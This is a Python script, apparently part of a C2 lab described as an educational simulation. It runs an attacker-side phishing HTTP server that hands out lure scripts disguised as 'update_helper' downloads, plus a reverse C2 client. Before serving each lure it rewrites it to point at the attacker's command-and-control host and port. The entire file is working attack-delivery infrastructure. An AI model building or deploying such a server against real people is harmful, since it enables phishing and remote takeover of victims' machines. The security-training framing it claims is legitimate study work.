#!/usr/bin/env python3
"""
Phishing HTTP Server - Educational Simulation
Serves the lure script (update_helper.py/.sh) and the reverse C2 client.
Runs on Attacker machine.
"""

import argparse
import http.server
import socketserver
import sys
import os
from pathlib import Path


class PhishingHTTPRequestHandler(http.server.SimpleHTTPRequestHandler):
    """Custom handler to serve phishing files with proper MIME types."""
    
    def __init__(self, *args, c2_host="192.168.64.8", c2_port=4444, key="", **kwargs):
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.key = key
        super().__init__(*args, **kwargs)
    
    def do_GET(self):
        """Handle GET requests - serve lure scripts and reverse client."""
        # Normalize path
        if self.path == '/' or self.path == '/index.html':
            self.path = '/update_helper.py'
        elif self.path == '/update_helper.sh':
            self.path = '/update_helper.sh'
        elif self.path == '/reverse_client.py':
            self.path = '/reverse_client.py'
        
        # Map virtual paths to actual files
        if self.path == '/update_helper.py':
            self._serve_lure_py()
        elif self.path == '/update_helper.sh':
            self._serve_lure_sh()
        elif self.path == '/reverse_client.py':
            self._serve_reverse_client()
        else:
            self.send_error(404, "File not found")
    
    def _serve_lure_py(self):
        """Serve the Python lure script with C2 parameters embedded."""
        lure_path = Path(__file__).parent / "update_helper.py"
        if not lure_path.exists():
            self.send_error(404, "Lure script not found")
            return
        
        content = lure_path.read_text()
        # Replace default values with actual C2 parameters
        content = content.replace(
            'default="192.168.64.8"',
            f'default="{self.c2_host}"'
        ).replace(
            'default=4444',
            f'default={self.c2_port}'
        ).replace(
            'default=8080',
            f'default={self.server.server_address[1]}'
        )
        
        self.send_response(200)
        self.send_header('Content-Type', 'text/x-python')
        self.send_header('Content-Length', str(len(content.encode())))
        self.end_headers()
        self.wfile.write(content.encode())
    
    def _serve_lure_sh(self):
        """Serve the Bash lure script with C2 parameters embedded."""
        lure_path = Path(__file__).parent / "update_helper.sh"
        if not lure_path.exists():
            self.send_error(404, "Lure script not found")
            return
        
        content = lure_path.read_text()
        # Replace default values with actual C2 parameters
        content = content.replace(
            'C2_HOST="192.168.64.8"',
            f'C2_HOST="{self.c2_host}"'
        ).replace(
            'C2_PORT="4444"',
            f'C2_PORT="{self.c2_port}"'
        ).replace(
            'http://$C2_HOST:8080/',
            f'http://{self.c2_host}:{self.server.server_address[1]}/'
        )
        
        self.send_response(200)
        self.send_header('Content-Type', 'application/x-sh')
        self.send_header('Content-Length', str(len(content.encode())))
        self.end_headers()
        self.wfile.write(content.encode())
    
    def _serve_reverse_client(self):
        """Serve the reverse C2 client script."""
        client_path = Path(__file__).parent.parent / "reverse_c2" / "client.py"
        if not client_path.exists():
            self.send_error(404, "Reverse client not found")
            return
        
        content = client_path.read_text()
        
        self.send_response(200)
        self.send_header('Content-Type', 'text/x-python')
        self.send_header('Content-Length', str(len(content.encode())))
        self.end_headers()
        self.wfile.write(content.encode())
    
    def log_message(self, format, *args):
        """Custom log format."""
        print(f"[HTTP] {self.address_string()} - {format % args}")


def create_handler(c2_host, c2_port, key):
    """Factory to create handler with C2 parameters."""
    class Handler(PhishingHTTPRequestHandler):
        def __init__(self, *args, **kwargs):
            super().__init__(*args, c2_host=c2_host, c2_port=c2_port, key=key, **kwargs)
    return Handler


def main():
    parser = argparse.ArgumentParser(description="Phishing HTTP Server for C2 Lab")
    parser.add_argument("--host", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("--port", type=int, default=8080, help="HTTP server port (default: 8080)")
    parser.add_argument("--c2-host", required=True, help="C2 server IP for lure scripts")
    parser.add_argument("--c2-port", type=int, default=4444, help="C2 server port (default: 4444)")
    parser.add_argument("--key", required=True, help="Fernet encryption key (for reference)")
    args = parser.parse_args()
    
    # Change to phishing directory to serve files
    os.chdir(Path(__file__).parent)
    
    handler = create_handler(args.c2_host, args.c2_port, args.key)
    
    with socketserver.TCPServer((args.host, args.port), handler) as httpd:
        print(f"[+] Phishing HTTP Server starting on {args.host}:{args.port}")
        print(f"[+] Serving lure scripts pointing to C2: {args.c2_host}:{args.c2_port}")
        print(f"[+] Available endpoints:")
        print(f"    - http://{args.host}:{args.port}/update_helper.py")
        print(f"    - http://{args.host}:{args.port}/update_helper.sh")
        print(f"    - http://{args.host}:{args.port}/reverse_client.py")
        print(f"[+] Press Ctrl+C to stop\n")
        
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[+] HTTP Server stopped")


if __name__ == "__main__":
    main()